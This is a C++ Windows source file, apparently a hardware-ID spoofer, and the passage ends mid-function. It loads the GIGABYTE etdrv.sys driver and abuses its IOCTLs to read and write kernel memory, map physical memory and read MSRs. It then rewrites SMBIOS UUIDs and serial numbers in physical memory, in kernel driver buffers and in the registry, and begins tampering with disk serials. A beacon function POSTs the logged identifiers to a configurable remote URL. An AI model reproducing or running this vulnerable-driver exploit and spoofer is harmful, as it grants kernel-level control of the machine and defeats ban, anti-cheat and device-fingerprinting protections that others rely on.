// language: C++, file: s4probe.cpp, target: Windows x64 (mingw-w64 static, console)
// Step 4 probe for GIGABYTE etdrv.sys:
//   a) ntoskrnl base = LSTAR - 0x6B8C40 (KiSystemCall64 RVA from ntkrnlmp.pdb); verify MZ + module list walk
//   b) SMBIOS: read WmipSMBiosTablePhysicalAddress/Length/VersionInfo, map the physical table via
//      0xc3502004, patch Type 1/2/4, verify physical + RSMB + registry SMBiosData; WMI verified by workflow
//   c) disk serial: PhysicalDriveN handle -> FILE_OBJECT (SystemExtendedHandleInformation) ->
//      DeviceObject -> DriverObject/DeviceExtension, search cached serial, patch, re-query StorageQuery
//   d) dxgkrnl: collect module bases only (structure work offline)
// Kernel read/write primitive: 0xc3502808 memcpy {u64 dst, u64 src, u32 size}.
#include <windows.h>
#include <winioctl.h>
#include <winhttp.h>
#include <cstdio>
#include <cstdarg>
#include <cstdint>
#include <cstring>
#include <string>
#include <vector>
#include <algorithm>

static std::string g_beacon;
static FILE* g_out = nullptr;

static void BeaconPost(const char* body) {
    if (g_beacon.empty()) return;
    std::wstring w(g_beacon.begin(), g_beacon.end());
    URL_COMPONENTS uc{}; uc.dwStructSize = sizeof(uc);
    wchar_t host[256] = L""; wchar_t path[1024] = L"";
    uc.lpszHostName = host; uc.dwHostNameLength = 255;
    uc.lpszUrlPath = path; uc.dwUrlPathLength = 1023;
    if (!WinHttpCrackUrl(w.c_str(), (DWORD)w.size(), 0, &uc)) return;
    std::wstring req = path;
    if (uc.lpszExtraInfo && uc.dwExtraInfoLength) req.append(uc.lpszExtraInfo, uc.dwExtraInfoLength);
    if (req.empty()) req = L"/";
    for (int attempt = 0; attempt < 2; attempt++) {
        HINTERNET hS = WinHttpOpen(L"s4probe/1.0", WINHTTP_ACCESS_TYPE_NO_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
        if (!hS) return;
        WinHttpSetTimeouts(hS, 3000, 3000, 3000, 5000);
        HINTERNET hC = WinHttpConnect(hS, host, uc.nPort, 0);
        bool ok = false;
        if (hC) {
            HINTERNET hR = WinHttpOpenRequest(hC, L"POST", req.c_str(), nullptr, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, 0);
            if (hR) {
                DWORD len = (DWORD)strlen(body);
                if (WinHttpSendRequest(hR, L"Content-Type: text/plain; charset=utf-8\r\n", (DWORD)-1L, (LPVOID)body, len, len, 0) && WinHttpReceiveResponse(hR, nullptr)) ok = true;
                WinHttpCloseHandle(hR);
            }
            WinHttpCloseHandle(hC);
        }
        WinHttpCloseHandle(hS);
        if (ok) return;
        Sleep(120);
    }
}

// Log: stdout + file + beacon. LogF: stdout + file only (bulky output).
static void LogV(bool beacon, const char* fmt, va_list ap) {
    char buf[2048]; vsnprintf(buf, sizeof(buf), fmt, ap);
    fputs(buf, stdout); fputs("\n", stdout); fflush(stdout);
    if (g_out) { fputs(buf, g_out); fputs("\n", g_out); fflush(g_out); }
    if (beacon) BeaconPost(buf);
}
static void Log(const char* fmt, ...) { va_list ap; va_start(ap, fmt); LogV(true, fmt, ap); va_end(ap); }
static void LogF(const char* fmt, ...) { va_list ap; va_start(ap, fmt); LogV(false, fmt, ap); va_end(ap); }

static std::string Hex(const uint8_t* p, size_t n) {
    static const char* H = "0123456789abcdef";
    std::string s; s.reserve(n * 3);
    for (size_t i = 0; i < n; i++) { if (i) s += ' '; s += H[p[i] >> 4]; s += H[p[i] & 15]; }
    return s;
}
static std::string W2U(const std::wstring& w) {
    if (w.empty()) return std::string();
    int need = WideCharToMultiByte(CP_UTF8, 0, w.c_str(), (int)w.size(), nullptr, 0, nullptr, nullptr);
    std::string s; s.resize(need > 0 ? need : 0);
    if (need > 0) WideCharToMultiByte(CP_UTF8, 0, w.c_str(), (int)w.size(), &s[0], need, nullptr, nullptr);
    return s;
}

// ---------------- driver ----------------
static const wchar_t* SVC = L"spufme_s4probe";
static const wchar_t* STAGED = L"C:\\Windows\\Temp\\spufme_s4probe.sys";
static bool LoadDrv(const std::wstring& src) {
    if (!CopyFileW(src.c_str(), STAGED, FALSE)) {
        DWORD e = GetLastError();
        Log("driver copy skipped err=%lu", e);
    }
    SC_HANDLE scm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_ALL_ACCESS);
    if (!scm) { Log("OpenSCManager err=%lu", GetLastError()); return false; }
    SC_HANDLE h = CreateServiceW(scm, SVC, SVC, SERVICE_ALL_ACCESS, SERVICE_KERNEL_DRIVER, SERVICE_DEMAND_START,
                                 SERVICE_ERROR_NORMAL, STAGED, nullptr, nullptr, nullptr, nullptr, nullptr);
    if (!h) {
        DWORD e = GetLastError();
        if (e == ERROR_SERVICE_EXISTS) h = OpenServiceW(scm, SVC, SERVICE_ALL_ACCESS);
        if (!h) { Log("CreateService/OpenService err=%lu", e); CloseServiceHandle(scm); return false; }
    }
    BOOL ok = StartServiceW(h, 0, nullptr);
    DWORD e = GetLastError();
    Log("StartService ok=%d err=%lu", ok ? 1 : 0, ok ? 0 : e);
    CloseServiceHandle(h); CloseServiceHandle(scm);
    return ok != 0 || e == ERROR_SERVICE_ALREADY_RUNNING;
}

#pragma pack(push, 8)
struct MsrPacket { uint32_t op; uint32_t msr; uint64_t value; };
struct MapPacket { uint32_t iftype; uint32_t bus; uint64_t addr; uint32_t space; uint32_t length; };
struct CopyPacket { uint64_t dst; uint64_t src; uint32_t size; uint32_t pad; };
#pragma pack(pop)

static bool IsKernelVa(uint64_t va) { return (va >> 48) == 0xFFFF && va != 0xFFFFFFFFFFFFFFFFULL; }

static bool KRead(HANDLE dev, uint64_t va, void* dst, uint32_t size) {
    CopyPacket in{}; in.dst = (uint64_t)(uintptr_t)dst; in.src = va; in.size = size;
    uint8_t out[24]; DWORD ret = 0; SetLastError(0);
    return DeviceIoControl(dev, 0xC3502808, &in, sizeof(in), out, sizeof(out), &ret, nullptr) != 0;
}
static bool KWrite(HANDLE dev, uint64_t va, const void* src, uint32_t size) {
    CopyPacket in{}; in.dst = va; in.src = (uint64_t)(uintptr_t)src; in.size = size;
    uint8_t out[24]; DWORD ret = 0; SetLastError(0);
    return DeviceIoControl(dev, 0xC3502808, &in, sizeof(in), out, sizeof(out), &ret, nullptr) != 0;
}
static bool KRead64(HANDLE dev, uint64_t va, uint64_t& v) { v = 0; if (!IsKernelVa(va)) return false; return KRead(dev, va, &v, 8); }
static bool KRead32(HANDLE dev, uint64_t va, uint32_t& v) { v = 0; if (!IsKernelVa(va)) return false; return KRead(dev, va, &v, 4); }

static uint64_t ReadMsr(HANDLE dev, uint32_t msr) {
    MsrPacket in{}; in.op = 1; in.msr = msr;
    uint8_t out[16] = {}; DWORD ret = 0;
    if (!DeviceIoControl(dev, 0xC3502580, &in, 16, out, 16, &ret, nullptr)) return 0;
    uint64_t v = 0; memcpy(&v, out + 8, 8); return v;
}

static uint64_t MapPhys(HANDLE dev, uint64_t phys, uint32_t len, DWORD& errOut) {
    MapPacket in{}; in.iftype = 0; in.bus = 0; in.addr = phys; in.space = 0; in.length = len;
    uint8_t out[24] = {}; DWORD ret = 0; SetLastError(0);
    BOOL ok = DeviceIoControl(dev, 0xC3502004, &in, sizeof(in), out, sizeof(out), &ret, nullptr);
    errOut = ok ? 0 : GetLastError();
    uint64_t va = 0; if (ok) memcpy(&va, out, 8);
    return ok ? va : 0;
}
static bool UnmapPhys(HANDLE dev, uint64_t va) {
    uint8_t out[8]; DWORD ret = 0;
    return DeviceIoControl(dev, 0xC3502008, &va, 8, out, 8, &ret, nullptr) != 0;
}

// ---------------- RAM map for containment checks ----------------
static std::vector<std::pair<uint64_t, uint64_t>> g_ram;
static void LoadRamMap() {
    HKEY hk;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, L"HARDWARE\\RESOURCEMAP\\System Resources\\Physical Memory", 0, KEY_READ, &hk) != ERROR_SUCCESS) return;
    DWORD sz = 0, type = 0;
    if (RegQueryValueExW(hk, L".Translated", nullptr, &type, nullptr, &sz) != ERROR_SUCCESS || sz < 32) { RegCloseKey(hk); return; }
    std::vector<uint8_t> buf(sz);
    if (RegQueryValueExW(hk, L".Translated", nullptr, &type, buf.data(), &sz) != ERROR_SUCCESS) { RegCloseKey(hk); return; }
    RegCloseKey(hk);
    const uint8_t* p = buf.data(); const uint8_t* end = p + buf.size();
    uint32_t count = *(const uint32_t*)p; p += 4;
    if (count == 0 || count > 64) return;
    for (uint32_t i = 0; i < count && p + 16 <= end; i++) {
        p += 8; if (p + 8 > end) break;
        uint32_t n = *(const uint32_t*)(p + 4); p += 8;
        if (n > 100000) break;
        for (uint32_t j = 0; j < n; j++) {
            if (p + 20 > end) break;
            const uint8_t* d = p; p += 20;
            if (d[0] == 3) {
                uint64_t s = *(const uint64_t*)(d + 4); uint32_t l = *(const uint32_t*)(d + 12);
                if (l > 0) g_ram.push_back({ s, (uint64_t)l });
            }
        }
    }
}
static bool InRam(uint64_t phys, uint64_t len) {
    for (auto& r : g_ram) if (phys >= r.first && phys + len <= r.first + r.second) return true;
    return false;
}

// ---------------- module list walk ----------------
struct ModInfo { std::wstring name; uint64_t base; uint32_t size; };
static std::vector<ModInfo> WalkModules(HANDLE dev, uint64_t kbase) {
    std::vector<ModInfo> mods;
    uint64_t head = kbase + 0xEF5230; // PsLoadedModuleList
    uint64_t flink = 0;
    if (!KRead64(dev, head, flink)) { Log("MODLIST: cannot read PsLoadedModuleList head"); return mods; }
    uint64_t cur = flink;
    for (int i = 0; i < 1024 && cur && cur != head; i++) {
        if (!IsKernelVa(cur)) break;
        uint8_t ent[0x70];
        if (!KRead(dev, cur, ent, sizeof(ent))) { Log("MODLIST: read failed at entry %d va=0x%llX", i, (unsigned long long)cur); break; }
        uint64_t next = *(uint64_t*)(ent + 0x00);
        uint64_t dllBase = *(uint64_t*)(ent + 0x30);
        uint32_t sizeOfImage = *(uint32_t*)(ent + 0x40);
        uint16_t nameLen = *(uint16_t*)(ent + 0x58);
        uint64_t nameBuf = *(uint64_t*)(ent + 0x60);
        std::wstring name;
        if (nameLen > 0 && nameLen <= 256 && IsKernelVa(nameBuf)) {
            wchar_t wb[130] = {}; uint16_t rd = nameLen < 256 ? nameLen : 256;
            if (KRead(dev, nameBuf, wb, rd)) name.assign(wb, rd / 2);
        }
        mods.push_back({ name, dllBase, sizeOfImage });
        cur = next;
    }
    return mods;
}

// ---------------- SMBIOS ----------------
struct SmbInfo { bool ok = false; int type1 = -1, type2 = -1, type4 = -1; };
static size_t SmbStrOff(const std::vector<uint8_t>& t, size_t strStart, uint8_t idx, size_t& outLen) {
    outLen = 0; if (idx == 0) return (size_t)-1;
    size_t p = strStart; uint8_t cur = 1;
    while (p < t.size()) {
        size_t e = p; while (e < t.size() && t[e] != 0) e++;
        if (cur == idx) { outLen = e - p; return p; }
        cur++; p = e + 1;
        if (p < t.size() && t[p] == 0) break;
    }
    return (size_t)-1;
}
static SmbInfo WalkSmbios(const std::vector<uint8_t>& t) {
    SmbInfo r;
    size_t off = 0;
    while (off + 4 <= t.size()) {
        uint8_t type = t[off], slen = t[off + 1];
        if (slen < 4) break;
        size_t strStart = off + slen;
        if (strStart > t.size()) break;
        if (type == 1 && r.type1 < 0) r.type1 = (int)off;
        else if (type == 2 && r.type2 < 0) r.type2 = (int)off;
        else if (type == 4 && r.type4 < 0) r.type4 = (int)off;
        if (type == 127) { r.ok = true; break; }
        size_t next = strStart;
        while (next + 1 < t.size() && !(t[next] == 0 && t[next + 1] == 0)) next++;
        next += 2;
        if (next <= off) break;
        off = next;
    }
    return r;
}
static std::string GuidStr(const uint8_t* u) {
    char b[64];
    snprintf(b, sizeof(b), "%08X-%04X-%04X-%02X%02X-%02X%02X%02X%02X%02X%02X",
        *(const uint32_t*)u, *(const uint16_t*)(u + 4), *(const uint16_t*)(u + 6),
        u[8], u[9], u[10], u[11], u[12], u[13], u[14], u[15]);
    return b;
}
// SMBIOS structure header = type(1) len(1) handle(2). Type 1: mfg 0x04, product 0x05, version 0x06,
// serial 0x07, uuid 0x08..0x17, wakeup 0x18, sku 0x19, family 0x1a. Type 2: serial idx 0x07. Type 4: serial idx 0x20.
static void SmbSummary(const char* label, const std::vector<uint8_t>& t, const SmbInfo& si) {
    std::string uuid = "?", t1ser = "?", t1sku = "?", t2ser = "?", t4ser = "?";
    if (si.type1 >= 0) {
        const uint8_t* p = t.data() + si.type1;
        uuid = GuidStr(p + 0x08);
        size_t l = 0, o;
        o = SmbStrOff(t, si.type1 + p[1], p[0x07], l); if (o != (size_t)-1) t1ser.assign((const char*)t.data() + o, l);
        o = SmbStrOff(t, si.type1 + p[1], p[0x19], l); if (o != (size_t)-1) t1sku.assign((const char*)t.data() + o, l);
    }
    if (si.type2 >= 0) {
        const uint8_t* p = t.data() + si.type2;
        size_t l = 0, o = SmbStrOff(t, si.type2 + p[1], p[0x07], l);
        if (o != (size_t)-1) t2ser.assign((const char*)t.data() + o, l);
    }
    if (si.type4 >= 0) {
        const uint8_t* p = t.data() + si.type4;
        size_t l = 0, o = SmbStrOff(t, si.type4 + p[1], p[0x20], l);
        if (o != (size_t)-1) t4ser.assign((const char*)t.data() + o, l);
    }
    Log("%s uuid=%s t1serial=%s t1sku=%s t2serial=%s t4serial=%s", label, uuid.c_str(), t1ser.c_str(), t1sku.c_str(), t2ser.c_str(), t4ser.c_str());
}
static std::string SpoofSameLen(const std::string& in) {
    static const char* H = "0123456789ABCDEF";
    std::string s = in;
    for (auto& c : s) {
        if (c >= '0' && c <= '9') c = H[15 - (c - '0')];
        else if (c >= 'A' && c <= 'F') c = H[15 - (c - 'A')];
        else if (c >= 'a' && c <= 'f') c = (char)tolower(H[15 - (c - 'a')]);
    }
    return s;
}

static std::vector<uint8_t> g_smbOrig, g_smbPatched;
static std::vector<uint64_t> g_serialHits;
static uint64_t g_storportBase = 0;
static bool IsPoolVa(uint64_t va) { return va >= 0xFFFF800000000000ULL && va < 0xFFFFF00000000000ULL; }

// search for needle in buffer; returns all offsets
static std::vector<size_t> FindAll(const std::vector<uint8_t>& hay, const std::string& needle) {
    std::vector<size_t> hits;
    if (needle.empty() || hay.size() < needle.size()) return hits;
    auto it = std::search(hay.begin(), hay.end(), needle.begin(), needle.end());
    while (it != hay.end()) {
        hits.push_back((size_t)(it - hay.begin()));
        it = std::search(it + 1, hay.end(), needle.begin(), needle.end());
    }
    return hits;
}

static void StepSmbios(HANDLE dev, uint64_t kbase) {
    Log("--- SMBIOS ---");
    uint64_t phys = 0; uint32_t len = 0, ver = 0;
    if (!KRead64(dev, kbase + 0xFD70E8, phys) || !KRead32(dev, kbase + 0xFD7038, len) || !KRead32(dev, kbase + 0xFD7064, ver)) {
        Log("SMBIOS: failed reading WmipSMBios* globals"); return;
    }
    Log("SMBIOS: WmipSMBiosTablePhysicalAddress=0x%llX Length=%u VersionInfo=0x%08X", (unsigned long long)phys, len, ver);
    if (!phys || !len || len > 0x10000) { Log("SMBIOS: invalid globals; abort"); return; }

    // RSMB raw
    UINT rsz = GetSystemFirmwareTable('RSMB', 0, nullptr, 0);
    std::vector<uint8_t> rraw(rsz);
    if (rsz <= 8 || GetSystemFirmwareTable('RSMB', 0, rraw.data(), rsz) != rsz) { Log("SMBIOS: RSMB query failed sz=%u", rsz); return; }
    uint32_t rlen = *(uint32_t*)(rraw.data() + 4);
    if (8 + (size_t)rlen > rraw.size()) { Log("SMBIOS: bad RSMB length %u", rlen); return; }
    std::vector<uint8_t> orig(rraw.begin() + 8, rraw.begin() + 8 + rlen);
    SmbInfo si = WalkSmbios(orig);
    Log("SMBIOS: RSMB raw=%u table_len=%u type1@%d type2@%d type4@%d", rsz, rlen, si.type1, si.type2, si.type4);
    SmbSummary("SMBIOS BEFORE", orig, si);

    // map physical table
    uint32_t mapLen = (uint32_t)(((phys & 0xFFF) + len + 0xFFF) & ~0xFFFULL);
    if (mapLen < 0x1000) mapLen = 0x1000;
    DWORD me = 0;
    uint64_t va = MapPhys(dev, phys, mapLen, me);
    if (!va) { Log("SMBIOS: map phys 0x%llX len 0x%X FAIL err=%lu", (unsigned long long)phys, mapLen, me); return; }
    Log("SMBIOS: mapped phys=0x%llX len=0x%X -> va=0x%llX inRam=%d", (unsigned long long)phys, mapLen, (unsigned long long)va, InRam(phys, len) ? 1 : 0);
    std::vector<uint8_t> physCopy(len);
    memcpy(physCopy.data(), (const void*)(uintptr_t)va, len);
    Log("SMBIOS: phys copy matches RSMB table: %d (phys head=[%s])", memcmp(physCopy.data(), orig.data(), len) == 0 ? 1 : 0, Hex(physCopy.data(), 32 < len ? 32 : len).c_str());

    // dump raw Type 1/2/4 structures for offline offset verification
    for (int which = 0; which < 3; which++) {
        int off = which == 0 ? si.type1 : (which == 1 ? si.type2 : si.type4);
        if (off < 0) { LogF("SMBDUMP type%d: absent", which == 0 ? 1 : (which == 1 ? 2 : 4)); continue; }
        uint8_t sl = orig[off + 1]; size_t dn = sl < 0x60 ? sl : 0x60;
        LogF("SMBDUMP type%d@%d len=0x%X [%s]", which == 0 ? 1 : (which == 1 ? 2 : 4), off, sl, Hex(&orig[off], dn).c_str());
    }

    // build patched table
    std::vector<uint8_t> patched = orig;
    SmbInfo ps = WalkSmbios(patched);
    if (ps.type1 < 0) { Log("SMBIOS: no type 1; abort patch"); UnmapPhys(dev, va); return; }
    uint8_t newUuid[16] = { 0x44,0x33,0x22,0x11, 0x66,0x55, 0x88,0x77, 0x99,0xaa, 0xbb,0xcc,0xdd,0xee,0xff,0x01 };
    memcpy(&patched[ps.type1 + 0x08], newUuid, 16);
    auto patchStr = [&](int typeOff, uint8_t idxField) -> std::string {
        if (typeOff < 0) return "";
        uint8_t idx = patched[typeOff + idxField];
        if (!idx) return "";
        size_t l = 0, o = SmbStrOff(patched, typeOff + patched[typeOff + 1], idx, l);
        if (o == (size_t)-1) return "";
        std::string cur((const char*)patched.data() + o, l);
        std::string rep = SpoofSameLen(cur);
        if (rep.empty()) rep = cur;
        memcpy(&patched[o], rep.data(), l);
        return rep;
    };
    std::string repT1ser = patchStr(ps.type1, 0x07), repT1sku = patchStr(ps.type1, 0x19);
    std::string repT2ser = patchStr(ps.type2, 0x07), repT4ser = patchStr(ps.type4, 0x20);
    Log("SMBIOS planned: uuid=44332211-5566-7788-99AA-BBCCDDEEFF01 t1serial=%s t1sku=%s t2serial=%s t4serial=%s",
        repT1ser.c_str(), repT1sku.c_str(), repT2ser.c_str(), repT4ser.c_str());

    Log("SMBIOS: table phys inRam=%d -> writing mapped view", InRam(phys, len) ? 1 : 0);
    // write patched table into the mapped physical view
    memcpy((void*)(uintptr_t)va, patched.data(), len);
    // physical re-read from mapping
    std::vector<uint8_t> reRead(len);
    memcpy(reRead.data(), (const void*)(uintptr_t)va, len);
    Log("SMBIOS VERIFY physical: re-read matches patched=%d", memcmp(reRead.data(), patched.data(), len) == 0 ? 1 : 0);

    // RSMB re-query after write
    UINT r2sz = GetSystemFirmwareTable('RSMB', 0, nullptr, 0);
    std::vector<uint8_t> r2(r2sz);
    if (r2sz > 8 && GetSystemFirmwareTable('RSMB', 0, r2.data(), r2sz) == r2sz) {
        uint32_t l2 = *(uint32_t*)(r2.data() + 4);
        if (8 + (size_t)l2 <= r2.size()) {
            std::vector<uint8_t> t2(r2.begin() + 8, r2.begin() + 8 + l2);
            SmbInfo s2 = WalkSmbios(t2);
            Log("SMBIOS VERIFY RSMB: raw=%u matches_patched=%d", r2sz, (l2 == len && memcmp(t2.data(), patched.data(), len) == 0) ? 1 : 0);
            SmbSummary("SMBIOS AFTER-RSMB", t2, s2);
        }
    } else Log("SMBIOS VERIFY RSMB: re-query failed");

    // registry SMBiosData
    {
        HKEY hk;
        const wchar_t* path = L"SYSTEM\\CurrentControlSet\\Services\\mssmbios\\Data";
        if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, path, 0, KEY_READ | KEY_WRITE, &hk) == ERROR_SUCCESS) {
            DWORD sz = 0, type = 0;
            LONG r = RegQueryValueExW(hk, L"SMBiosData", nullptr, &type, nullptr, &sz);
            if (r == ERROR_SUCCESS && sz > 8) {
                std::vector<uint8_t> regv(sz);
                if (RegQueryValueExW(hk, L"SMBiosData", nullptr, &type, regv.data(), &sz) == ERROR_SUCCESS) {
                    bool eqOrig = (sz == rraw.size() && memcmp(regv.data(), rraw.data(), sz) == 0);
                    bool eqTab = (sz == len && memcmp(regv.data(), orig.data(), sz) == 0);
                    Log("SMBIOS REG: SMBiosData size=%lu eq_before_raw=%d eq_before_table=%d head=[%s]", (unsigned long)sz, eqOrig ? 1 : 0, eqTab ? 1 : 0, Hex(regv.data(), 24 < sz ? 24 : sz).c_str());
                    std::vector<uint8_t> newreg;
                    if (eqOrig) newreg = rraw, memcpy(&newreg[8], patched.data(), len);
                    else if (eqTab) newreg = patched;
                    else if (sz == rraw.size() && memcmp(regv.data() + 8, orig.data(), len) == 0) newreg = regv, memcpy(&newreg[8], patched.data(), len);
                    if (!newreg.empty()) {
                        LONG w = RegSetValueExW(hk, L"SMBiosData", 0, REG_BINARY, newreg.data(), (DWORD)newreg.size());
                        std::vector<uint8_t> rb(newreg.size());
                        DWORD rsz2 = (DWORD)rb.size();
                        LONG rr = RegQueryValueExW(hk, L"SMBiosData", nullptr, &type, rb.data(), &rsz2);
                        Log("SMBIOS REG PATCH: write=%ld readback_match=%d", w, (rr == ERROR_SUCCESS && rsz2 == newreg.size() && memcmp(rb.data(), newreg.data(), newreg.size()) == 0) ? 1 : 0);
                    } else Log("SMBIOS REG: layout unknown - not patched");
                }
            } else Log("SMBIOS REG: SMBiosData value absent r=%ld sz=%lu", r, (unsigned long)sz);
            RegCloseKey(hk);
        } else Log("SMBIOS REG: mssmbios\\Data key not openable");
    }
    g_smbOrig = orig; g_smbPatched = patched;
    UnmapPhys(dev, va);
}

// Patch an SMBIOS table copy in place: Type 1 UUID + serial(0x07) + sku(0x19), Type 2 serial(0x07), Type 4 serial(0x20).
static bool PatchSmbiosTableCopy(std::vector<uint8_t>& t) {
    SmbInfo s = WalkSmbios(t);
    if (s.type1 < 0) return false;
    uint8_t newUuid[16] = { 0x44,0x33,0x22,0x11, 0x66,0x55, 0x88,0x77, 0x99,0xaa, 0xbb,0xcc,0xdd,0xee,0xff,0x01 };
    memcpy(&t[s.type1 + 0x08], newUuid, 16);
    auto ps = [&](int off, uint8_t idxField) {
        if (off < 0) return;
        uint8_t idx = t[off + idxField];
        if (!idx) return;
        size_t l = 0, o = SmbStrOff(t, off + t[off + 1], idx, l);
        if (o == (size_t)-1) return;
        std::string cur((const char*)t.data() + o, l), rep = SpoofSameLen(cur);
        if (!rep.empty()) memcpy(&t[o], rep.data(), l);
    };
    ps(s.type1, 0x07); ps(s.type1, 0x19); ps(s.type2, 0x07); ps(s.type4, 0x20);
    return true;
}

// WMI path: mssmbios.sys holds the raw SMBIOS data in global SMBiosData objects
// (.data 0x8480 SMBiosData, 0x84c0 SMbiosLightData, 0x8440 BiosData, 0x8500 AcpiData, 0x8540 RegistersData;
//  each: u32 size @+0x2c, u8* buffer @+0x38). Patch the SMBIOS table inside those buffers + registry value.
static void StepSmbiosWmi(HANDLE dev, const std::vector<ModInfo>& mods) {
    Log("--- SMBIOS WMI (mssmbios.sys) ---");
    if (g_smbOrig.empty() || g_smbPatched.empty()) { Log("SMBIOSWMI: no patched table available"); return; }
    const size_t len = g_smbOrig.size();
    uint64_t mss = 0;
    for (auto& m : mods) { std::string nm = W2U(m.name); for (auto& c : nm) c = (char)tolower((unsigned char)c); if (nm == "mssmbios.sys") { mss = m.base; break; } }
    if (!IsKernelVa(mss)) { Log("SMBIOSWMI: mssmbios.sys not in module list"); }
    else {
        Log("SMBIOSWMI: mssmbios.sys base=0x%llX", (unsigned long long)mss);
        struct SmbObj { uint32_t off; const char* name; };
        static const SmbObj kObjs[] = { {0x8480,"SMBiosData"}, {0x84c0,"SMbiosLightData"}, {0x8440,"BiosData"}, {0x8500,"AcpiData"}, {0x8540,"RegistersData"} };
        for (const auto& o : kObjs) {
            uint8_t ob[0x40];
            if (!KRead(dev, mss + o.off, ob, sizeof(ob))) { Log("SMBIOSWMI %s: read object failed", o.name); continue; }
            uint32_t osz = *(uint32_t*)(ob + 0x2c);
            uint64_t buf = *(uint64_t*)(ob + 0x38);
            uint32_t rd = osz > 0x4000 ? 0x4000 : osz;
            if (!IsKernelVa(buf) || rd == 0) { Log("SMBIOSWMI %s obj=0x%llX size=%u buf=0x%llX (empty)", o.name, (unsigned long long)(mss + o.off), osz, (unsigned long long)buf); continue; }
            std::vector<uint8_t> vb(rd, 0);
            if (!KRead(dev, buf, vb.data(), rd)) { Log("SMBIOSWMI %s: KRead buf 0x%llX failed", o.name, (unsigned long long)buf); continue; }
            Log("SMBIOSWMI %s obj=0x%llX size=%u buf=0x%llX head=[%s]", o.name, (unsigned long long)(mss + o.off), osz, (unsigned long long)buf, Hex(vb.data(), 24 < rd ? 24 : rd).c_str());
            // The SMBiosData / SMbiosLightData buffers hold RawSMBIOSData: 8-byte header (length at +4) + table.
            // (Their table can differ from the firmware table - e.g. zeroed UUID - so parse + patch them directly.)
            size_t tOff = (size_t)-1, tLen = 0;
            if (rd > 0x30) {
                uint32_t hdrLen = *(uint32_t*)(vb.data() + 4);
                if (hdrLen >= 0x30 && hdrLen + 8 <= rd) { tOff = 8; tLen = hdrLen; }
                else if (WalkSmbios(vb).type1 >= 0) { tOff = 0; tLen = rd; }
            }
            if (tOff != (size_t)-1 && std::string(o.name) != "BiosData" && std::string(o.name) != "AcpiData" && std::string(o.name) != "RegistersData") {
                std::vector<uint8_t> tb(vb.begin() + tOff, vb.begin() + tOff + tLen);
                if (PatchSmbiosTableCopy(tb)) {
                    bool w = KWrite(dev, buf + tOff, tb.data(), (uint32_t)tLen);
                    std::vector<uint8_t> rb(tLen, 0); KRead(dev, buf + tOff, rb.data(), (uint32_t)tLen);
                    Log("SMBIOSWMI %s PATCH buf+0x%X len=%u write=%d verify_kread=%d", o.name, (unsigned)tOff, (unsigned)tLen, w ? 1 : 0, memcmp(rb.data(), tb.data(), tLen) == 0 ? 1 : 0);
                } else {
                    Log("SMBIOSWMI %s: table header found at +0x%X len=%u but parse failed (no type 1)", o.name, (unsigned)tOff, (unsigned)tLen);
                }
            } else {
                Log("SMBIOSWMI %s: no SMBIOS table signature in buffer (not a raw table object)", o.name);
            }
        }
    }
    // registry SMBiosData: diff vs RSMB orig, then patch table region keeping header
    {
        HKEY hk;
        const wchar_t* path = L"SYSTEM\\CurrentControlSet\\Services\\mssmbios\\Data";
        if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, path, 0, KEY_READ | KEY_WRITE, &hk) == ERROR_SUCCESS) {
            DWORD sz = 0, type = 0;
            if (RegQueryValueExW(hk, L"SMBiosData", nullptr, &type, nullptr, &sz) == ERROR_SUCCESS && sz >= 8 + len) {
                std::vector<uint8_t> regv(sz);
                if (RegQueryValueExW(hk, L"SMBiosData", nullptr, &type, regv.data(), &sz) == ERROR_SUCCESS) {
                    int firstDiff = -1;
                    for (size_t k = 0; k < len && 8 + k < sz; k++) if (regv[8 + k] != g_smbOrig[k]) { firstDiff = (int)k; break; }
                    Log("SMBIOSWMI REG: value size=%lu table_region_matches_orig=%d firstDiff=%d", (unsigned long)sz, firstDiff < 0 ? 1 : 0, firstDiff);
                    if (firstDiff >= 0) LogF("SMBIOSWMI REG diff: reg=0x%02X orig=0x%02X at table+0x%X", regv[8 + firstDiff], g_smbOrig[firstDiff], firstDiff);
                    std::vector<uint8_t> nv = regv;
                    memcpy(&nv[8], g_smbPatched.data(), len);
                    LONG w = RegSetValueExW(hk, L"SMBiosData", 0, REG_BINARY, nv.data(), (DWORD)nv.size());
                    std::vector<uint8_t> rb(nv.size()); DWORD rsz = (DWORD)rb.size();
                    LONG rr = RegQueryValueExW(hk, L"SMBiosData", nullptr, &type, rb.data(), &rsz);
                    Log("SMBIOSWMI REG PATCH: write=%ld readback_match=%d", w, (rr == ERROR_SUCCESS && rsz == nv.size() && memcmp(rb.data(), nv.data(), nv.size()) == 0) ? 1 : 0);
                }
            } else Log("SMBIOSWMI REG: SMBiosData missing/short sz=%lu", (unsigned long)sz);
            RegCloseKey(hk);
        }
    }
    // Control\SystemInformation values (mssmbios cached strings)
    {
        HKEY hk;
        if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, L"SYSTEM\\CurrentControlSet\\Control\\SystemInformation", 0, KEY_READ, &hk) == ERROR_SUCCESS) {
            wchar_t name[128]; DWORD idx = 0, nlen;
            while (nlen = 128, RegEnumValueW(hk, idx++, name, &nlen, nullptr, nullptr, nullptr, nullptr) == ERROR_SUCCESS) {
                wchar_t val[512]; DWORD vsz = sizeof(val), vt = 0;
                if (RegQueryValueExW(hk, name, nullptr, &vt, (LPBYTE)val, &vsz) == ERROR_SUCCESS && (vt == REG_SZ || vt == REG_EXPAND_SZ))
                    LogF("SYSINFO %-28ls = %ls", name, val);
            }
            RegCloseKey(hk);
        }
    }
}

// ---------------- disk ----------------
#define SystemExtendedHandleInformation 64
struct HandleEntryEx {
    void* Object; ULONG_PTR UniqueProcessId; ULONG_PTR HandleValue; ULONG GrantedAccess;
    USHORT CreatorBackTraceIndex; USHORT ObjectTypeIndex; ULONG HandleAttributes; ULONG Reserved;
};
typedef LONG (WINAPI *pNtQSI)(ULONG, PVOID, ULONG, PULONG);

static uint64_t FindFileObject(HANDLE h) {
    HMODULE nt = GetModuleHandleW(L"ntdll.dll");
    auto q = (pNtQSI)GetProcAddress(nt, "NtQuerySystemInformation");
    if (!q) return 0;
    ULONG sz = 1 << 20;
    std::vector<uint8_t> buf;
    for (int tries = 0; tries < 8; tries++) {
        buf.resize(sz);
        ULONG need = 0;
